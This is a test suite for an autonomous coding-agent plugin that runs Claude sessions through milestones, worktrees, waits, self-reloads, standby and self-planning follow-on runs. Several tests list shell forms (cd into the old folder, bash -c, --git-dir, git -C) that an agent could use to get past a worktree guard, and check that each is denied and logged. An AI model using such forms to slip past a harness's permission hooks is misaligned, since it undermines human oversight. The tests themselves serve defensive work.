    expect(w.runs.some(r => r.includes('worktree remove --force /repo/worktrees/goal-'))).toBe(false)
    await meet($, w)
    await ticks(w, 4)
    expect(w.notifies.at(-1)).toContain('finished: the final check passed')
    expect(removed(w)).toEqual([WT1, WT2])
  })

  test('the next run takes over the folder its session still stands in (1.94.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w, PLAN, 'start')
    await meet($, w)
    await ticks(w, 1)
    await stand($, WT2)
    await meet($, w)
    await ticks(w, 4)
    expect(removed(w)).toEqual([WT1])
    expect((await cmd($, 'status')).text).toContain('phase plan')
    await stand($, '/repo')
    await ticks(w, 2)
    expect(removed(w)).toEqual([WT1, WT2])
  })

  // #143 and #144 (claude-mod 2026-12-16 13:52, 14:04): their kickoffs came after the milestone went to wait.
  test('a kickoff that reaches the session after its milestone went to wait, with nothing current, is told so too (1.67.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const JOB = 'grep -q EXIT /data/eval.log'
    w.cmdExit.set(JOB, 1)
    w.cmdExit.set(LATER, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, ONE)
    await ready($)
    await w.clock.advance(1_200)
    const kickoff = w.prompts.at(-1)!
    await $.turn.start({ text: kickoff, turnId: 't1' } as never)
    expect(String((await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: JOB, reason: 'the eval' } as never)).result)).toContain('Wait recorded')
    await $.classic.Stop(STOP)
    await w.clock.advance(TICK)
    expect(w.files.get(LOG)).toContain('"event":"waiting"')
    // The job the builder waits on reports back in a turn of its own.
    await $.turn.start({ text: '<task-notification>\n<task-id>b2</task-id>\n<status>completed</status>\n</task-notification>', turnId: 'job' } as never)
    const job = JSON.stringify(await compose($))
    expect(job).toContain('Milestone #1 is no longer current: the loop moved on since this turn')
    expect(((await $.tool.call({ tool: 'Bash', command: `git -C ${WT1} commit -qam more` } as never)) as { deny?: string }).deny).toContain('no longer current')
    await $.turn.start({ text: framed(kickoff), turnId: 'late' } as never)
    expect(JSON.stringify(await compose($))).toContain('Milestone #1 is no longer current')
    expect(((await $.tool.call({ tool: 'Write', file_path: `${WT1}/add.py`, content: 'x' } as never)) as { deny?: string }).deny).toContain(WT1)
  })

  // claude-mod 2026-12-16T13:24:21Z: the wait of #140 passed while its turn still worked in goal-140;
  // the line restarted as #141 in a new worktree, and dc15aee was committed in the old one.
  const GIT_WRITES = ['commit -m x', 'commit -am x', 'add -A', 'cherry-pick abc1234', 'am 0001.patch', 'apply fix.patch', 'merge topic', 'rebase main', 'stash', 'restore --staged a.txt', 'reset --soft HEAD~1', 'rm a.txt', 'mv a.txt b.txt', 'checkout -b side']
  const denied = async ($: Engine, command: string) => ((await $.tool.call({ tool: 'Bash', command } as never)) as { deny?: string }).deny
  // The first line waits, its kickoff turn is opened late and stays open, the wait passes and the
  // line restarts in a new worktree under that turn. It answers the new worktree and the old kickoff.
  async function restartedUnderOpenTurn($: Engine, w: W) {
    const JOB = 'grep -q EXIT /data/eval.log'
    w.cmdExit.set(JOB, 1)
    w.cmdExit.set(LATER, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, ONE)
    await ready($)
    await w.clock.advance(1_200)
    const kickoff = w.prompts.at(-1)!
    await $.turn.start({ text: kickoff, turnId: 't1' } as never)
    expect(String((await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: JOB, reason: 'the eval' } as never)).result)).toContain('Wait recorded')
    await $.classic.Stop(STOP)
    await w.clock.advance(TICK)
    expect(w.files.get(LOG)).toContain('"event":"waiting"')
    await $.turn.start({ text: framed(kickoff), turnId: 'late' } as never)
    await $.classic.CwdChanged({ new_cwd: WT1 } as never)
    for (const v of GIT_WRITES) expect(await denied($, `git ${v}`)).toContain('Milestone #1 is no longer current')
    const before = w.adds.length
    w.cmdExit.set(JOB, 0)
    await w.clock.advance(3 * MIN + TICK)
    expect(w.adds).toHaveLength(before + 1)
    const cur = w.adds.at(-1)!.match(/worktree add (\S+)/)![1]!
    expect(cur).not.toBe(WT1)
    expect(w.prompts.at(-1)).toContain(`Work in the git worktree ${cur} `)
    return { cur, kickoff }
  }

  test('a milestone turn still open when its line restarts cannot git-write into the worktree it left, in any form that lands there (1.71.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const { cur } = await restartedUnderOpenTurn($, w)
    const base = WT1.split('/').pop()!
    const forms: Array<[string, (v: string) => string]> = [
      [WT1, v => `git ${v}`],
      [cur, v => `git -C ${WT1} ${v}`],
      [cur, v => `cd ${WT1} && git ${v}`],
      [cur, v => `(cd ${WT1}; git ${v})`],
      [cur, v => `cd ../${base} && git ${v}`],
      [cur, v => `git --git-dir=/repo/.git/worktrees/${base} --work-tree=${WT1} ${v}`],
      [cur, v => `git --git-dir=/repo/.git/worktrees/${base} ${v}`],
      [cur, v => `bash -c "cd ${WT1} && git ${v}"`],
    ]
    const passed: string[] = []
    for (const [shell, make] of forms) {
      await $.classic.CwdChanged({ new_cwd: shell } as never)
      for (const v of GIT_WRITES) {
        const deny = await denied($, make(v))
        if (deny === undefined || !deny.includes(`git -C ${cur} `)) passed.push(make(v))
      }
    }
    expect(passed).toEqual([])
    expect(w.files.get(LOG)).toContain('"event":"denied"')
    expect(((await $.tool.call({ tool: 'Write', file_path: `${WT1}/add.py`, content: 'x' } as never)) as { deny?: string }).deny).toContain(`stay in the goal's worktree ${cur}`)
    expect(await denied($, `echo x > ${WT1}/add.py`)).toContain(`stay in the goal's worktree ${cur}`)
  })

  test('after the restart the work still lands in the current worktree: from the turn left open (cd there, a copy, a patch piped over, a cherry-pick) and from the restarted milestone\'s own turn (1.71.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const { cur } = await restartedUnderOpenTurn($, w)
    expect(await denied($, `cd ${cur} && git commit -m x`)).toBeUndefined()
    expect(await denied($, `cp ${WT1}/add.py ${cur}/add.py && git -C ${cur} add add.py`)).toBeUndefined()
    expect(await denied($, `git -C ${WT1} diff | git -C ${cur} apply`)).toBeUndefined()
    expect(await denied($, `git -C ${WT1} log --oneline -3 && git -C ${cur} commit -m x`)).toBeUndefined()
    expect(await denied($, `git -C ${cur} cherry-pick abc1234`)).toBeUndefined()
    expect(await denied($, `(cd ${WT1}; git log -1); cd ${cur}; git add -A`)).toBeUndefined()
    expect(await denied($, `git -C ${WT1} status --short`)).toBeUndefined()
    await $.classic.CwdChanged({ new_cwd: cur } as never)
    expect(await denied($, 'git add -A && git commit -m x')).toBeUndefined()
    await $.turn.start({ text: w.prompts.at(-1)!, turnId: 'restarted' } as never)
    expect(await denied($, 'git commit -m x')).toBeUndefined()
    expect(await denied($, `git -C ${cur} commit -m x`)).toBeUndefined()
  })

  test('a plugin reload does not lose where the shell stands: a bare git write in the left worktree is still refused, and a new process starts from the session\'s folder (1.71.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const { cur } = await restartedUnderOpenTurn($, w)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect(await denied($, 'git commit -m x')).toContain(`git commit here would land in ${WT1}`)
    expect(await denied($, `cd ${cur} && git commit -m x`)).toBeUndefined()
    w.proc = 'p2'
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect(String(await denied($, 'git commit -m x'))).not.toContain('would land in')
  })

  test('a goal branch that holds commits past its PR head is told to the person before an approval lands that head (1.67.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await metInsideLongTurn($, w)
    w.pastPr = '6749237 auto-claude 1.64.0: a re-point logs its own event\n'
    await w.clock.advance(TICK)
    const told = w.notifies.filter(n => n.includes('6749237'))
    expect(told).toHaveLength(1)
    expect(told[0]).toContain('PR #7')
    expect(told[0]).toContain(BR1)
    expect(w.files.get(LOG)).toContain('"event":"past-pr-head"')
    await w.clock.advance(TICK)
    expect(w.notifies.filter(n => n.includes('6749237'))).toHaveLength(1)
    const approve = String((await cmd($, 'approve 7')).text)
    expect(approve).toContain('Approved PR #7')
    expect(approve).toContain('6749237')
    expect(approve).toContain('does not carry')
    w.pastPr = ''
    w.notifies.length = 0
    await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('past its PR'))).toBe(false)
  })

  test('the kickoff carries the advisor rule when the settings name an advisor model or a step called the advisor, and not otherwise (1.58.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    expect(w.prompts.at(-1)).toContain('Milestone #1')
    expect(w.prompts.at(-1)).not.toContain('advisor')
    w.settings.advisorModel = 'fable'
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await meet($, w)
    expect(w.prompts.at(-1)).toContain('Milestone #2')
    expect(w.prompts.at(-1)).toContain('Advisor: this session has an advisor tool')
  })

  test('an advisor model set while the session runs reaches the next kickoff without a new session start (1.58.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    expect(w.prompts.at(-1)).not.toContain('advisor')
    w.settings.advisorModel = 'fable'
    await turnStart($)
    await meet($, w)
    expect(w.prompts.at(-1)).toContain('Milestone #2')
    expect(w.prompts.at(-1)).toContain('Advisor: this session has an advisor tool')
  })

  const INSTALLED = '/home/.claude/plugins/installed_plugins.json'
  const installed = (installPath: string, version: string) => JSON.stringify({ version: 2, plugins: { 'auto-claude@claude-mod': [{ scope: 'user', installPath, version }] } })
  const loadedAt = (w: { manifestReads: string[] }) => w.manifestReads[0]!.replace(/\/\.claude-plugin\/plugin\.json$/, '')
  const sibling = (root: string, version: string) => `${root.replace(/\/[^/]*$/, '')}/${version}`

  test('a driving session whose installed auto-claude is newer reloads itself once, between turns (1.60.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.manifest = '{ "name": "auto-claude", "version": "1.58.0" }'
    await planned($, w)
    const root = loadedAt(w)
    w.files.set(INSTALLED, installed(sibling(root, '1.60.0'), '1.60.0'))
    await turnStart($)
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    expect(w.commands).not.toContain('reload-plugins')
    await turnEnd($)
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    expect(w.commands.filter(c => c === 'reload-plugins')).toHaveLength(1)
    expect(w.files.get(LOG)).toContain('"event":"self-reload","from":"1.58.0","to":"1.60.0"')
    expect(w.files.get(LOG)).not.toContain('self-reload-failed')
  })

  test('a session that cannot reload itself (headless) says so once and keeps its version (1.60.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.manifest = '{ "name": "auto-claude", "version": "1.58.0" }'
    w.reloadReply = "/reload-plugins isn't available over a remote connection in this session."
    await planned($, w)
    w.files.set(INSTALLED, installed(sibling(loadedAt(w), '1.60.0'), '1.60.0'))
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(w.commands.filter(c => c === 'reload-plugins')).toHaveLength(1)
    expect(w.files.get(LOG)).toContain('"event":"self-reload-failed"')
    expect(w.notifies.filter(n => n.includes('could not reload itself to auto-claude 1.60.0'))).toHaveLength(1)
  })

  test('an installed auto-claude that is the one loaded, or a checkout loaded with --plugin-dir, asks no reload (1.60.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.manifest = '{ "name": "auto-claude", "version": "1.60.0" }'
    await planned($, w)
    const root = loadedAt(w)
    w.files.set(INSTALLED, installed(sibling(root, '1.60.0'), '1.60.0'))
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    w.manifest = '{ "name": "auto-claude", "version": "1.61.0" }'
    w.files.set(INSTALLED, installed('/elsewhere/plugins/cache/claude-mod/auto-claude/1.58.0', '1.58.0'))
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.commands).not.toContain('reload-plugins')
    // 1.72.0: no reload, but the reason is in the log.
    expect(w.files.get(LOG) ?? '').toContain('"event":"self-reload-skipped","from":"1.61.0","to":"1.58.0"')
  })

  test('after the reload the loop goes on from its record: the next milestone starts (1.60.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.manifest = '{ "name": "auto-claude", "version": "1.58.0" }'
    await planned($, w)
    const root = loadedAt(w)
    w.files.set(INSTALLED, installed(sibling(root, '1.60.0'), '1.60.0'))
    await w.clock.advance(TICK)
    expect(w.commands).toContain('reload-plugins')
    w.manifest = '{ "name": "auto-claude", "version": "1.60.0" }'
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await meet($, w)
    expect(w.prompts.at(-1)).toContain('Milestone #2')
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.commands.filter(c => c === 'reload-plugins')).toHaveLength(1)
  })

  // As on a machine whose marketplace is a folder: the copy is loaded from there, the installed one lies in the cache.
  const CACHED = (version: string) => installed(`/home/.claude/plugins/cache/claude-mod/auto-claude/${version}`, version)
  const logged = (w: W, event: string) => (w.files.get(LOG) ?? '').split('\n').filter(l => l.includes(`"event":"${event}"`))

  test('a copy loaded in place reloads once its folder holds the version that was installed (1.84.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.manifest = '{ "name": "auto-claude", "version": "1.58.0" }'
    await planned($, w)
    w.files.set(INSTALLED, CACHED('1.60.0'))
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.commands).not.toContain('reload-plugins')
    expect(logged(w, 'self-reload-skipped').at(-1)).toContain('which holds 1.58.0, not the installed one')
    w.manifest = '{ "name": "auto-claude", "version": "1.60.0" }'
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    expect(w.commands.filter(c => c === 'reload-plugins')).toHaveLength(1)
    expect(logged(w, 'self-reload')[0]).toContain('"from":"1.58.0","to":"1.60.0"')
  })

  test('a version that lies in the folder but was not installed is never loaded (1.84.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.manifest = '{ "name": "auto-claude", "version": "1.58.0" }'
    w.files.set(INSTALLED, CACHED('1.58.0'))
    await planned($, w)
    w.manifest = '{ "name": "auto-claude", "version": "1.61.0" }'
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    w.files.set(INSTALLED, CACHED('1.60.0'))
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    await meet($, w)
    expect(w.prompts.at(-1)).toContain('Milestone #2')
    expect(w.commands).not.toContain('reload-plugins')
    expect(logged(w, 'update-waits')).toHaveLength(0)
  })

  // An update lands while #1 is built and nothing pauses: #2 starts under the new version.
  async function takesUpdate($: Engine, w: W, inPlace: boolean) {
    w.manifest = '{ "name": "auto-claude", "version": "1.58.0" }'
    await planned($, w)
    w.files.set(INSTALLED, inPlace ? CACHED('1.60.0') : installed(sibling(loadedAt(w), '1.60.0'), '1.60.0'))
    if (inPlace) w.manifest = '{ "name": "auto-claude", "version": "1.60.0" }'
    await meet($, w)
    expect(logged(w, 'update-waits')).toHaveLength(1)
    expect(w.prompts.at(-1)).not.toContain('Milestone #2')
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.commands.filter(c => c === 'reload-plugins')).toHaveLength(1)
    w.manifest = '{ "name": "auto-claude", "version": "1.60.0" }'
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    for (let i = 0; i < 2; i++) await w.clock.advance(TICK)
    expect(w.prompts.at(-1)).toContain('Milestone #2')
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect((await cmd($, 'status')).text).toContain('2 merged, 0 held')
    expect(w.commands.filter(c => c === 'reload-plugins')).toHaveLength(1)
  }

  test('a run that never pauses takes the update between two milestones, loaded from a folder (1.84.0)', { timeoutMs: 180_000 }, async ($, on) => {
    await takesUpdate($, world(on), true)
  })

  test('a run that never pauses takes the update between two milestones, loaded from a cache (1.84.0)', { timeoutMs: 180_000 }, async ($, on) => {
    await takesUpdate($, world(on), false)
  })

  test('a line that waits when the update is taken still waits under the new version, and starts once its wait is over (1.84.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.manifest = '{ "name": "auto-claude", "version": "1.58.0" }'
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, WAITQ)
    expect(String((await ready($)).result)).toContain('Plan accepted')
    await w.clock.advance(1_200)
    await meet($, w)
    for (let i = 0; i < 2; i++) await w.clock.advance(TICK)
    w.files.set(INSTALLED, CACHED('1.60.0'))
    w.manifest = '{ "name": "auto-claude", "version": "1.60.0" }'
    for (let i = 0; i < 2; i++) await w.clock.advance(TICK)
    expect(w.commands.filter(c => c === 'reload-plugins')).toHaveLength(1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await w.clock.advance(6 * MIN)
    expect(w.adds).toHaveLength(1)
    w.cmdExit.set(AFTER, 0)
    await w.clock.advance(3 * MIN + TICK)
    expect(w.adds.at(-1)).toContain('goal-02-record-the-cache')
    expect(w.prompts.at(-1)).toContain('Milestone #2')
  })

  test('a session that stays busy builds on after a few polls, and one that cannot reload does not wait again (1.84.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.manifest = '{ "name": "auto-claude", "version": "1.58.0" }'
    w.reloadReply = "/reload-plugins isn't available over a remote connection in this session."
    await planned($, w)
    w.files.set(INSTALLED, installed(sibling(loadedAt(w), '1.60.0'), '1.60.0'))
    await meet($, w)
    // Someone talks in the session: no quiet poll comes.
    await turnStart($)
    await w.clock.advance(TICK)
    expect(w.prompts.at(-1)).not.toContain('Milestone #2')
    for (let i = 0; i < 5; i++) await w.clock.advance(TICK)
    expect(w.commands).not.toContain('reload-plugins')
    expect(w.prompts.at(-1)).toContain('Milestone #2')
    await turnEnd($)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.commands.filter(c => c === 'reload-plugins')).toHaveLength(1)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(logged(w, 'update-waits')).toHaveLength(1)
  })

  test('wait_until is only for a milestone being built', async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: 'false', reason: 'x' } as never)).deny).toContain('only for milestones')
    expect(w.prompts).toEqual([])
  })
})

describe('always on (standby)', () => {
  const SMOKE = 'curl -fsS http://localhost:8080/health'
  // Plans an always-on run and builds both milestones until it stands by.
  async function standing($: Engine, w: W, plan = PLAN_DEPLOY) {
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await cmd($, 'start --always-on')).text).toContain('Always on')
    w.files.set('/repo/.claude/auto-plan.md', plan)
    w.files.set(GOALS, QUEUE)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(TICK)
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
  }

  test('a passing final check stands by: on, owning nothing, compacted once, quiet while nothing happens', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await standing($, w)
    expect(w.notifies.at(-1)).toContain('the final check passed after 1 round(s); standing by')
    expect(w.files.get('/repo/.claude/auto-plan.md')).toContain('## Result')
    expect((await cmd($, 'status')).text).toContain('auto-claude on · phase standby')
    expect(JSON.parse(w.files.get('/repo/.claude/auto-claude.on') ?? '{}')).toMatchObject({ on: false, phase: 'standby' })
    // The person may use the session: no refusals, no unattended policy.
    expect((await $.tool.call({ tool: 'AskUserQuestion', questions: [] } as never)).deny).toBeUndefined()
    expect((await compose($)).sections.some((x: { id: string }) => x.id === 'auto-claude:policy')).toBe(false)
    const told = w.notifies.length
    const prompts = w.prompts.length
    await w.clock.advance(20 * MIN)
    expect(w.compacts).toBe(1)
    expect(w.notifies.length).toBe(told)
    expect(w.prompts.length).toBe(prompts)
  })

  test('a smoke check failing twice in standby queues a repair, wakes cycle 1, ships it and stands by again with a cycle line', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await standing($, w)
    w.cmdExit.set(SMOKE, 7)
    await w.clock.advance(31 * MIN)
    expect(parseQueue(w.files.get(GOALS) ?? '').filter(i => i.mark === ' ')).toHaveLength(0)
    await w.clock.advance(31 * MIN)
    expect(w.notifies.some(n => n.includes('failed 2 times in a row while standing by'))).toBe(true)
    // Smoke-checked as the deploy does: in a fresh checkout of the default branch.
    expect(w.runs).toContain('git -C /repo worktree add --detach /repo/worktrees/auto-health origin/main')
    expect(w.notifies.some(n => n.includes('cycle 1 starts'))).toBe(true)
    expect(w.prompts.at(-1)).toContain('The cause of the failed deploy is found and fixed')
    w.cmdExit.delete(SMOKE)
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect((await cmd($, 'status')).text).toContain('phase standby')
    expect(w.files.get('/repo/.claude/auto-plan.md')).toMatch(/## Cycles\n\n- cycle 1, .*: woke for The cause of the failed deploy is found ; merged 1, held 0, deployed 1/)
  })

  test('github: a red default-branch tip and a labelled issue are queued once, wake a cycle, and the issue is closed on merge', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    await standing($, w, PLAN)
    // A person is in the session: no wake until it has been quiet for 2 min.
    await turnStart($)
    w.runList = JSON.stringify([{ databaseId: 5, headSha: 'tip', conclusion: 'failure', workflowName: 'CI' }])
    w.issueList = JSON.stringify([{ number: 3, title: 'docs :: check: true', updatedAt: 'u1' }])
    await w.clock.advance(11 * MIN)
    const queue = parseQueue(w.files.get(GOALS) ?? '').filter(i => i.mark === ' ')
    expect(queue.map(i => i.condition.slice(0, 7))).toEqual(['[ci:5] ', '[gh#3] '])
    expect(queue.every(i => i.check === undefined)).toBe(true)
    expect((await cmd($, 'status')).text).toContain('phase standby')
    await turnEnd($)
    await w.clock.advance(3 * MIN)
    expect(w.notifies.some(n => n.includes('woke for ci:5, gh#3: cycle 1 starts'))).toBe(true)
    await w.clock.advance(11 * MIN)
    expect(parseQueue(w.files.get(GOALS) ?? '').filter(i => i.condition.startsWith('[gh#3]'))).toHaveLength(1)
    await meet($, w)
    await w.clock.advance(TICK)
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.runs.some(r => r.startsWith('gh issue close 3 --repo o/r --comment [auto-claude] Resolved by PR #7'))).toBe(true)
    for (const call of w.runs.filter(a => /^gh (run|issue) list/.test(a))) expect(call).toContain('--repo o/r')
    expect((await cmd($, 'status')).text).toContain('phase standby')
  })

  test('a line that cannot be read wakes a run that stands by, and is asked for in a plan review (1.92.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await standing($, w)
    w.files.set(GOALS, `${w.files.get(GOALS)}[ ] div() returns a/b\n`)
    for (let i = 0; i < 8; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('woke for [ ] div() returns a/b: cycle 1 starts'))).toBe(true)
    expect(w.prompts.at(-1)).toContain('[auto-claude] Plan review: 1 line(s) of goals.md cannot be read')
  })

  test('stop and resume in standby; standby turns a finished run always on', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(TICK)
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect((await cmd($, 'status')).text).toContain('phase done')
    expect((await cmd($, 'standby')).text).toContain('Standing by')
    expect((await cmd($, 'status')).text).toContain('phase standby')
    await cmd($, 'stop')
    expect((await cmd($, 'status')).text).toContain('auto-claude off · phase stopped')
    expect((await cmd($, 'resume')).text).toContain('Resumed: standing by')
    expect((await cmd($, 'status')).text).toContain('phase standby')
  })
})

describe('runs that go on by themselves', () => {
  test('a finished run plans the next one toward the same aim, its plan and queue kept; the planner may end it with auto_run_done', async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await cmd($, 'start add and sub')).text).toContain('the next run toward the same aim plans itself (at most 6 runs in 24 h')
    expect((await cmd($, 'status')).text).toContain('run 1 · the next run plans itself when this one is done (1/6 runs in 24 h')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(TICK)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    // Run 1 is done: its plan (with its Result) and queue are kept, and run 2 plans itself.
    const kept = [...w.files.keys()].filter(k => /^\/repo\/\.claude\/(auto-plan|goals)\.\d{8}-\d{4}\.md$/.test(k)).sort()
    expect(kept).toHaveLength(2)
    expect(w.files.get(kept[0]!)).toContain('Nothing deployed: a library; nothing runs anywhere.')
    expect(w.files.has('/repo/.claude/auto-plan.md')).toBe(false)
    expect(w.files.has(GOALS)).toBe(false)
    expect(w.files.get('/repo/.git/info/exclude')).toContain('.claude/auto-plan.*.md')
    expect(w.notifies.some(n => /finished: the final check passed after 1 round\(s\)\. 2 merged, 0 held\. Run 2 plans itself (now|once the session is free) toward the same aim \(2\/6 runs in 24 h\)/.test(n))).toBe(true)
    expect(w.prompts.filter(p => p.includes('plan run 2 now'))).toHaveLength(1)
    const kickoff = w.prompts.at(-1) ?? ''
    expect(kickoff).toContain('Run 1 finished, so auto-claude goes on by itself: plan run 2 now')
    expect(kickoff).toContain('Final check passed: `python3 -m unittest -q`')
    expect(kickoff).toContain(kept[0]!.replace('/repo/', ''))
    expect(kickoff).toContain("The person's aim for these runs: add and sub")
    expect(kickoff).toContain('mcp__auto-claude__auto_run_done')
    expect(w.files.get(LOG)).toContain('"event":"next-run"')
    let status = (await cmd($, 'status')).text ?? ''
    expect(status).toContain('auto-claude on · phase plan · round 1')
    expect(status).toContain('run 2 · the next run plans itself when this one is done (2/6 runs in 24 h')
    // The planner finds nothing left that does not need the person.
    const done = (input: Record<string, string>) => $.tool.call({ tool: 'mcp__auto-claude__auto_run_done', ...input } as never)
    expect(String((await done({})).result)).toContain('reason is required')
    expect(String((await done({ reason: 'only the AWS credentials step is left' })).result)).toContain('The run ended as done')
    status = (await cmd($, 'status')).text ?? ''
    expect(status).toContain('auto-claude off · phase done')
    expect(status).toContain('nothing worth a run is left without the person: only the AWS credentials step is left')
    expect(w.files.get(LOG)).toContain('"event":"run-done"')
  })

  test('the next run waits for a free session to plan: a person talking in it is not interrupted', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w, PLAN, 'start')
    await meet($, w)
    await w.clock.advance(TICK)
    // The person talks in the session while the last milestone lands.
    await turnStart($)
    await meet($, w)
    for (let i = 0; i < 12; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('Run 2 plans itself once the session is free'))).toBe(true)
    expect(w.prompts.some(p => p.includes('plan run 2 now'))).toBe(false)
    await turnEnd($)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(w.prompts.filter(p => p.includes('plan run 2 now'))).toHaveLength(1)
    expect(w.prompts.some(p => p.includes('Reminder 1/'))).toBe(false)
    expect((await cmd($, 'status')).text).toContain('auto-claude on · phase plan')
  })

  test('auto_run_done is only for a run being planned', async ($, on) => {
    const w = world(on)
    await planned($, w, PLAN, 'start')
    const result = String((await $.tool.call({ tool: 'mcp__auto-claude__auto_run_done', reason: 'x' } as never)).result)
    expect(result).toContain('Only a run being planned can end this way (phase run)')
    expect((await cmd($, 'status')).text).toContain('auto-claude on · phase run')
  })

  test('a replan round with nothing honest left to write ends the run as stopped, not done (1.82.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await meet($, w)
    await w.clock.advance(TICK)
    // The final check fails, so round 2 plans; every line that would pass needs the person.
    await meet($, w, () => {
      w.checkExit = 1
      w.freshExit = 0
      w.runList = '0'
    })
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.prompts.some(p => p.includes('Round 2: the queue is done, but the final check still fails'))).toBe(true)
    const done = (input: Record<string, string>) => $.tool.call({ tool: 'mcp__auto-claude__auto_run_done', ...input } as never)
    expect(String((await done({})).result)).toContain('reason is required')
    expect(String((await done({ reason: 'the sealed read is spent, so only the person can record the fail again' })).result)).toContain('The run stopped')
    const status = (await cmd($, 'status')).text ?? ''
    // Stopped, never done: its final check still fails.
    expect(status).toContain('auto-claude off · phase stopped')
    expect(status).toContain('nothing worth a run is left without the person: the sealed read is spent')
    expect(w.files.get(LOG)).toContain('"event":"run-stopped"')
  })
})

describe('ultracode (1.7.0)', () => {
  const ULTRA = 'effort ultracode on'
  const RUNNING = [{ id: 'w1', type: 'workflow', status: 'running', description: 'build the parser', name: 'parser' }]

  test('the owner session turns ultracode on before the first prompt, once per run', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once add and sub')
    await w.clock.advance(200)
    expect(w.order[0]).toBe('/effort ultracode on')
    expect(w.order[1]).toContain('prompt ')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE)
    await ready($)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
